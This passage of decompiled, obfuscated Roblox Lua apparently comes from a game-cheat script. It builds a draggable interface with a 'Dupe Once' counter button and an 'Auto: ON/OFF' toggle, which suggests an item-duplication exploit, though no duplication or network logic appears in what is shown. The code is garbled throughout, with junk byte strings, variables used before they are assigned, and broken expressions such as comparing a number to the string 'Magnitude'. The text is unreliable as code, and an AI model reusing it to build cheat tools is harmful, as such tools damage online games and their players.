                    hX[205], hX[206] = 210, 215;
                    hX[204] = hX[187](hX[205], hX[206], hX[207]);
                    hX[30], hX[207] = hX[204], "Enum";
                    hX[206] = Env[hX[207]];
                    hX[207] = "Font";
                    hX[205] = hX[206].Font;
                    hX[210], hX[211] = "\xb8\xa9 \xa8", 24605988023490;
                    hX[187] = hX[205].GothamBold;
                    hX[31] = hX[187];
                    hX[210], hX[207] = "\x99GN\xe6\x9a\xcd\xe6JkUJn\x02\x8c\xd4^", hX[28];
                    hX[205][hX[206]] = hX[207];
                    hX[207] = hX[29];
                    hX[205][hX[206]] = hX[207];
                    hX[212], hX[210] = 30240226539265, "v\x0c\x06\xdc";
                    hX[211], w1 = "\x9e#\x00\xf8\x8b\x0f\x15\x86\x0e", nil;
                    hX[205][hX[206]] = "Auto: OFF";
                    hX[207] = hX[30];
                    hX[205][hX[206]] = hX[207];
                    hX[210], hX[212] = "n\xfe'L\xbd\xf7\x99\xd7", 14425989110333;
                    hX[207] = 10;
                    hX[205][hX[206]] = hX[207];
                    hX[207], hX[210] = hX[31], "\xf0\xb38\xb6:\x1a\xf2Ή\x1f\xcc#Z\x01G";
                    hX[205][hX[206]] = hX[207];
                    hX[207] = false;
                    hX[205][hX[206]] = hX[207];
                    hX[207], hX[211] = 0, 5281133578651;
                    hX[205][hX[206]] = hX[207];
                    hX[207] = 5;
                    hX[205][hX[206]] = hX[207];
                    hX[210], hX[211] = "M(rޕ<", 27594910659121;
                    hX[207] = hX[25];
                    hX[205][hX[206]] = hX[207];
                    hX[211], hX[207] = "m\xf6f", "Instance";
                    hX[206] = Env[hX[207]];
                    hX[22], hX[28] = nil, nil;
                    hX[205] = hX[206].new;
                    hX[212], hX[211] = 3670818440877, "\xc2;\xba\xff\x1e\x03\xc5t";
                    hX[210] = 3670818440877;
                    hX[206] = hX[205]("UICorner");
                    X1, hX[210], hX[18] = nil, "]se>K\x8b\xde\xff\xd7A#\x0e", nil;
                    hX[209] = 4156203583375;
                    hX[209], ZX = "UDim", nil;
                    hX[208] = Env[hX[209]];
                    hX[212] = 29834690803268;
                    hX[209] = "new";
                    hX[207] = hX[208].new;
                    hX[210], hX[209] = 8, 0;
                    hX[208] = hX[207](hX[209], hX[210]);
                    hX[32][hX[205]] = hX[208];
                    hX[211], hX[210] = 34654051778313, ";\x90}\x81\xf5B";
                    hX[211] = "Color3";
                    hX[207] = L[hX[20]];
                    hX[32][hX[205]] = hX[207];
                    hX[205] = L[hX[42]];
                    hX[208] = L[hX[20]];
                    hX[210] = Env[hX[211]];
                    hX[211] = "fromRGB";
                    hX[209] = hX[210].fromRGB;
                    hX[214], hX[213], hX[211], hX[212], hX[216] = 31951230515742, 78, 54, 60, 5794584840842;
                    hX[210] = {
                        hX[209](hX[211], hX[212], hX[213])
                    };
                    hX[207] = hX[205](hX[208], T(hX[210]));
                    L[hX[27]] = hX[207];
                    hX[209] = "Instance";
                    hX[208] = Env[hX[209]];
                    hX[205] = hX[208].new;
                    hX[214], hX[213] = 8885274333225, "\x9b\xdfd\xb3j\x1du\xca\xdd\xe3";
                    hX[212] = 8885274333225;
                    hX[210] = "UDim2";
                    hX[208] = hX[205]("TextButton");
                    L[hX[33]] = hX[208];
                    hX[209] = Env[hX[210]];
                    hX[213] = 5579785374246;
                    hX[215], hX[213], hX[211], hX[212] = "\x0e\xa8^", 0, -3, 1;
                    hX[205] = hX[209].new;
                    hX[210] = .56;
                    hX[209] = hX[205](hX[210], hX[211], hX[212], hX[213]);
                    hX[35], hX[211] = hX[209], "UDim2";
                    hX[210] = Env[hX[211]];
                    hX[214] = 5794584840842;
                    hX[211] = "new";
                    hX[205] = hX[210].new;
                    hX[213], hX[214], hX[212], hX[211] = 0, 0, 3, .44;
                    hX[210] = hX[205](hX[211], hX[212], hX[213], hX[214]);
                    hX[212], hX[36], hX[216] = "Color3", hX[210], "\xf4}EB\xa7\xb1*";
                    hX[211] = Env[hX[212]];
                    hX[212] = "fromRGB";
                    hX[205] = hX[211].fromRGB;
                    hX[213], hX[212], hX[214], Q1 = 241, 238, 248, nil;
                    hX[211] = hX[205](hX[212], hX[213], hX[214]);
                    hX[213], hX[37] = "Color3", hX[211];
                    hX[212] = Env[hX[213]];
                    hX[215] = 18;
                    hX[213] = "fromRGB";
                    hX[205] = hX[212].fromRGB;
                    hX[32], hX[213], hX[214] = nil, 11, 13;
                    hX[212] = hX[205](hX[213], hX[214], hX[215]);
                    hX[215] = "Enum";
                    hX[214] = Env[hX[215]];
                    hX[38] = hX[212];
                    hX[215] = "Font";
                    hX[213] = hX[214].Font;
                    hX[218], hX[219] = "f\xea\xbfB\xee%B;\x05U", 11195344278621;
                    hX[205] = hX[213].GothamBold;
                    hX[39] = hX[205];
                    hX[215], fX = hX[35], nil;
                    hX[213][hX[214]] = hX[215];
                    hX[218], hX[219] = "D\x07\xda%\xe7Yߕ", 32757151120277;
                    hX[215], hX[218] = hX[36], "\x18\xf0\x00@\xfe(H\x94\xa6\x97\x1c\xe6y\xa8\x04P";
                    hX[36], hX[30] = nil, nil;
                    hX[213][hX[214]] = hX[215];
                    hX[215] = hX[37];
                    hX[213][hX[214]] = hX[215];
                    hX[218], m1 = "C\xfa\xd7\xe2", nil;
                    hX[213][hX[214]] = "Dupe Once (0)";
                    hX[215] = hX[38];
                    hX[213][hX[214]] = hX[215];
                    L1, yX, hX[218], qX = nil, nil, "Ё\xe1\xda\x7f=Է", nil;
                    hX[218], hX[219], hX[215] = "\x0f\x05Q\xff", 5836445633181, 10;
                    hX[213][hX[214]] = hX[215];
                    hX[215] = hX[39];
                    hX[213][hX[214]] = hX[215];
                    hX[215] = false;
                    hX[213][hX[214]] = hX[215];
                    hX[220], hX[218] = 26128709775239, "\x14:\xe6\\\r\x9c\xb6\xb8\xf9\x0b\xfb\xa3\x02[]";
                    hX[218], hX[31], hX[215] = "7µ;3\xa7", nil, 0;
                    hX[213][hX[214]] = hX[215];
                    hX[215] = 5;
                    hX[213][hX[214]] = hX[215];
                    hX[219], hX[218], E1 = 15731728948381, "\x96\x0c\xe4ޏ\x03", nil;
                    hX[215] = hX[25];
                    hX[213][hX[214]] = hX[215];
                    hX[219], hX[215] = "\x939L", "Instance";
                    hX[214] = Env[hX[215]];
                    hX[213] = hX[214].new;
                    hX[38], hX[12] = nil, nil;
                    hX[218] = 29770543347238;
                    hX[214] = hX[213]("UICorner");
                    hX[218], hX[40] = "e\xe0Ƣ\\b\xe76a\x8d\xf2\xd9", hX[214];
                    hX[217] = 3432014923326;
                    hX[39], hX[217] = nil, "UDim";
                    hX[216] = Env[hX[217]];
                    hX[217] = "new";
                    hX[215] = hX[216].new;
                    LX, hX[218], hX[217] = nil, 8, 0;
                    hX[216] = hX[215](hX[217], hX[218]);
                    hX[40][hX[213]] = hX[216];
                    hX[218], hX[219] = "~\x027'\x1d0", 22181081917528;
                    hX[217] = 22181081917528;
                    hX[220], hX[25] = ";7Fb\t\xa1]\xd9Cָ\xde\x10a*bt", nil;
                    hX[215] = L[hX[33]];
                    hX[40][hX[213]] = hX[215];
                    hX[215] = r50;
                    hX[221], v9 = 31199260981440, nil;
                    hX[216] = "MouseButton1Click";
                    hX[213] = hX[215].MouseButton1Click;
                    hX[216] = function(...)
                        r44 = not r44;
                        v7 = {};
                        if r44 then
                            o = 1;
                            G = UDim2.new(o, -17, 0.5, -7);
                            if G then
                                o = z;
                                v7.Position = o;
                                if r44 then
                                    f = Color3.fromRGB(11, 13, 18);
                                    if f then
                                        g = o;
                                        v7.BackgroundColor3 = g;
                                        r42(L[hX[19]], v7);
                                        v11, v10 = {}, r42;
                                        v9 = r50;
                                        if r44 then
                                            K = Color3.fromRGB(238, 241, 248);
                                            if K then
                                                n = c;
                                                v11.BackgroundColor3 = n;
                                                y(g, v11);
                                                v12, v13, x = r42, {}, L[hX[14]];
                                                if r44 then
                                                    a = 238;
                                                    H = Color3.fromRGB(a, 241, 248);
                                                    if H then
                                                        a = u;
                                                        v13.Color = a;
                                                        i(n, v13);
                                                        return;
                                                    end;
                                                end;
                                                v13.Color = Color3.fromRGB(58, 64, 82);
                                                v12(x, v13);
                                                return;
                                            end;
                                        end;
                                        S = Color3.fromRGB(26, 29, 38);
                                        v11.BackgroundColor3 = S;
                                        v10(v9, v11);
                                        v12, v13 = r42, {};
                                        x = L[hX[14]];
                                        if r44 then
                                            v16 = 238;
                                            H = Color3.fromRGB(v16, 241, 248);
                                            if H then
                                                v16 = Y;
                                                v13.Color = v16;
                                                v15(S, v13);
                                                return;
                                            end;
                                        end;
                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                        v12(x, v13);
                                        return;
                                    end;
                                end;
                                Q1 = Color3.fromRGB(168, 174, 190);
                                v7.BackgroundColor3 = Q1;
                                r42(L[hX[19]], v7);
                                v11 = {};
                                v10 = r42;
                                v9 = r50;
                                if r44 then
                                    K = Color3.fromRGB(238, 241, 248);
                                    if K then
                                        X1 = T1;
                                        v11.BackgroundColor3 = X1;
                                        D1(Q1, v11);
                                        v13, v12 = {}, r42;
                                        x = L[hX[14]];
                                        if r44 then
                                            y1 = 238;
                                            H = Color3.fromRGB(y1, 241, 248);
                                            if H then
                                                y1 = b1;
                                                v13.Color = y1;
                                                F1(X1, v13);
                                                return;
                                            end;
                                        end;
                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                        v12(x, v13);
                                        return;
                                    end;
                                end;
                                q1 = Color3.fromRGB(26, 29, 38);
                                v11.BackgroundColor3 = q1;
                                v10(v9, v11);
                                v12, v13, x = r42, {}, L[hX[14]];
                                if r44 then
                                    R1 = 238;
                                    H = Color3.fromRGB(R1, 241, 248);
                                    if H then
                                        R1 = Z1;
                                        v13.Color = R1;
                                        m1(q1, v13);
                                        return;
                                    end;
                                end;
                                v13.Color = Color3.fromRGB(58, 64, 82);
                                v12(x, v13);
                                return;
                            end;
                        end;
                        G = UDim2.new(0, 3, 0.5, -7);
                        if r44 then
                            f = Color3.fromRGB(11, 13, 18);
                            if f then
                                B1 = h1;
                                v7.BackgroundColor3 = B1;
                                r42(L[hX[19]], v7);
                                v10, v11 = r42, {};
                                v9 = r50;
                                if r44 then
                                    K = Color3.fromRGB(238, 241, 248);
                                    if K then
                                        U1 = p1;
                                        v11.BackgroundColor3 = U1;
                                        f1(B1, v11);
                                        v13 = {};
                                        v12 = r42;
                                        x = L[hX[14]];
                                        if r44 then
                                            M1 = 238;
                                            H = Color3.fromRGB(M1, 241, 248);
                                            if H then
                                                M1 = J1;
                                                v13.Color = M1;
                                                I1(U1, v13);
                                                return;
                                            end;
                                        end;
                                        v13.Color = Color3.fromRGB(58, 64, 82);
                                        v12(x, v13);
                                        return;
                                    end;
                                end;
                                v1 = Color3.fromRGB(26, 29, 38);
                                v11.BackgroundColor3 = v1;
                                v10(v9, v11);
                                x, v13, v12 = L[hX[14]], {}, r42;
                                if r44 then
                                    G1 = 238;
                                    H = Color3.fromRGB(G1, 241, 248);
                                    if H then
                                        G1 = l1;
                                        v13.Color = G1;
                                        d1(v1, v13);
                                        return;
                                    end;
                                end;
                                v13.Color = Color3.fromRGB(58, 64, 82);
                                v12(x, v13);
                                return;
                            end;
                        end;
                        f = Color3.fromRGB(168, 174, 190);
                        x1 = Color3.fromRGB(168, 174, 190);
                        v7.BackgroundColor3 = x1;
                        r42(L[hX[19]], v7);
                        v10 = r42;
                        v9, v11 = r50, {};
                        if r44 then
                            K = Color3.fromRGB(238, 241, 248);
                            if K then
                                c1 = g1;
                                v11.BackgroundColor3 = c1;
                                V1(x1, v11);
                                x, v12 = L[hX[14]], r42;
                                v13 = {};
                                if r44 then
                                    W1 = 238;
                                    H = Color3.fromRGB(W1, 241, 248);
                                    if H then
                                        W1 = n1;
                                        v13.Color = W1;
                                        o1(c1, v13);
                                        return;
                                    end;
                                end;
                                v13.Color = Color3.fromRGB(58, 64, 82);
                                v12(x, v13);
                                return;
                            end;
                        end;
                        K = Color3.fromRGB(26, 29, 38);
                        u1 = Color3.fromRGB(26, 29, 38);
                        v11.BackgroundColor3 = u1;
                        v10(v9, v11);
                        v13, v12 = {}, r42;
                        x = L[hX[14]];
                        if r44 then
                            s1 = 238;
                            H = Color3.fromRGB(s1, 241, 248);
                            if H then
                                s1 = S1;
                                v13.Color = s1;
                                k1(u1, v13);
                                return;
                            end;
                        end;
                        H, f = Color3.fromRGB(58, 64, 82), nil;
                        v13.Color = H;
                        v12(x, v13); 
                    end;
                    hX[35], hX[215] = nil, "Connect";
                    hX[215] = hX[213][hX[215]];
                    hX[215] = hX[215](hX[213], hX[216]);
                    hX[215] = L[hX[33]];
                    hX[216] = "MouseButton1Click";
                    hX[213] = hX[215].MouseButton1Click;
                    hX[216] = function(...)
                        r45 = r45 + 1;
                        y = L[hX[33]];
                        y.Text = "Dupe Once (" .. tostring(r45) .. ")"; 
                    end;
                    hX[215] = "Connect";
                    hX[215] = hX[213][hX[215]];
                    hX[215] = hX[215](hX[213], hX[216]);
                    hX[215] = L[hX[20]];
                    hX[40], hX[220] = nil, "\xfa\xc3\xf7H\x17\xd4#\xdan\x13O\x94\x90\xb0\xf2~\x91";
                    hX[216] = "MouseButton1Click";
                    hX[213] = hX[215].MouseButton1Click;
                    hX[216] = function(...)
                        D = not r43;
                        r43 = D;
                        y = L[hX[20]];
                        v1 = "Text";
                        v7 = D;
                        f = r43 and "Auto: ON";
                        D, Z = D, f;
                        if f then
                            D = D;
                            y.Text = f;
                            v7 = {};
                            if r43 then
                                v13 = 238;
                                v12 = Color3.fromRGB(v13, 241, 248);
                                if v12 then
                                    v13 = x;
                                    v7.BackgroundColor3 = v13;
                                    if r43 then
                                        f = Color3.fromRGB(11, 13, 18);
                                        if f then
                                            H = v13;
                                            v7.TextColor3 = H;
                                            r42(L[hX[20]], v7);
                                            v11, v9, v10 = {}, L[hX[27]], r42;
                                            if r43 then
                                                g = 238;
                                                K = Color3.fromRGB(g, 241, 248);
                                                if K then
                                                    g = o;
                                                    v11.Color = g;
                                                    y(H, v11);
                                                    return;
                                                end;
                                            end;
                                            v11.Color = Color3.fromRGB(54, 60, 78);
                                            v10(v9, v11);
                                            return;
                                        end;
                                    end;
                                    i = Color3.fromRGB(210, 215, 228);
                                    v7.TextColor3 = i;
                                    r42(L[hX[20]], v7);
                                    v10 = r42;
                                    v11, v9 = {}, L[hX[27]];
                                    if r43 then
                                        v15 = 238;
                                        K = Color3.fromRGB(v15, 241, 248);
                                        if K then
                                            v15 = P;
                                            v11.Color = v15;
                                            z(i, v11);
                                            return;
                                        end;
                                    end;
                                    v11.Color = Color3.fromRGB(54, 60, 78);
                                    v10(v9, v11);
                                    return;
                                end;
                            end;
                            v12 = Color3.fromRGB(22, 25, 34);
                            v7.BackgroundColor3 = v12;
                            if r43 then
                                f = Color3.fromRGB(11, 13, 18);
                                if f then
                                    v17 = a;
                                    v7.TextColor3 = v17;
                                    r42(L[hX[20]], v7);
                                    v11 = {};
                                    v10, v9 = r42, L[hX[27]];
                                    if r43 then
                                        Y = 238;
                                        K = Color3.fromRGB(Y, 241, 248);
                                        if K then
                                            Y = D1;
                                            v11.Color = Y;
                                            n(v17, v11);
                                            return;
                                        end;
                                    end;
                                    v11.Color = Color3.fromRGB(54, 60, 78);
                                    v10(v9, v11);
                                    return;
                                end;
                            end;
                            f = Color3.fromRGB(210, 215, 228);
                            w = f;
                            v7.TextColor3 = w;
                            r42(L[hX[20]], v7);
                            v11, v10 = {}, r42;
                            v9 = L[hX[27]];
                            if r43 then
                                T1 = 238;
                                K = Color3.fromRGB(T1, 241, 248);
                                if K then
                                    T1 = F1;
                                    v11.Color = T1;
                                    s(w, v11);
                                    return;
                                end;
                            end;
                            K = Color3.fromRGB(54, 60, 78);
                            v11.Color = K;
                            v10(v9, v11);
                            return;
                        else
                            Z = "Auto: OFF";
                        end; 
                    end;
                    hX[217] = function(...)
                        D = r46;
                        D.Position = r47.Position;
                        D = r47;
                        D.Visible = false;
                        D = r46;
                        D.Visible = true; 
                    end;
                    hX[215] = "Connect";
                    hX[215] = hX[213][hX[215]];
                    hX[215] = hX[215](hX[213], hX[216]);
                    hX[216] = function(...)
                        D = r47;
                        D.Position = r46.Position;
                        D = r46;
                        D.Visible = false;
                        D = r47;
                        D.Visible = true; 
                    end;
                    hX[215] = r46;
                    hX[213] = function(arg1_18, arg2_18, arg3_18, ...)
                        r57 = arg2_18;
                        r58 = arg3_18;
                        r59 = false;
                        r60 = false;
                        D = arg1_18.InputBegan;
                        D.Connect(D, function(arg1_19, ...)
                            v1 = arg1_19;
                            if v1.UserInputType ~= Enum.UserInputType.MouseButton1 then
                                if v1.UserInputType ~= Enum.UserInputType.Touch then
                                    return;
                                end;
                            end;
                            r59 = true;
                            r60 = false;
                            r61 = v1.Position;
                            r62 = r57.Position; 
                        end);
                        D = r33.InputEnded;
                        D.Connect(D, function(arg1_20, ...)
                            v1 = arg1_20;
                            if v1.UserInputType ~= Enum.UserInputType.MouseButton1 then
                                if v1.UserInputType ~= Enum.UserInputType.Touch then
                                    return;
                                end;
                            end;
                            if r59 then
                                r59 = false;
                                if not r60 then
                                    if r58 then
                                        r58();
                                    end;
                                end;
                            end; 
                        end);
                        D = r33.InputChanged;
                        D.Connect(D, function(arg1_21, ...)
                            v1 = arg1_21;
                            if r59 then
                                if r61 then
                                    if r62 then
                                        if v1.UserInputType ~= Enum.UserInputType.MouseMovement then
                                            if arg1_21.UserInputType ~= Enum.UserInputType.Touch then
                                                return;
                                            end;
                                        end;
                                        Z = v1.Position - r61;
                                        if 6 < "Magnitude" then
                                            L[v10] = true;
                                        end;
                                        y = r57;
                                        y.Position = UDim2.new(0.5, r62.X.Offset + "X", 0.5, r62.Y.Offset + "Y");
                                    end;
                                end;
                            end; 
                        end); 
                    end;
                    hX[41], hX[5] = hX[213], nil;
                    hX[213] = hX[41](a1, hX[215], hX[216]);
                    hX[215] = r47;
                    hX[216] = r47;
                    hX[213] = hX[41](hX[215], hX[216], hX[217]);
                    return;
                else
                    hX[129] = B1.WaitForChild(B1, "PlayerGui");
                end;
            end;
        end;
    end;
end;
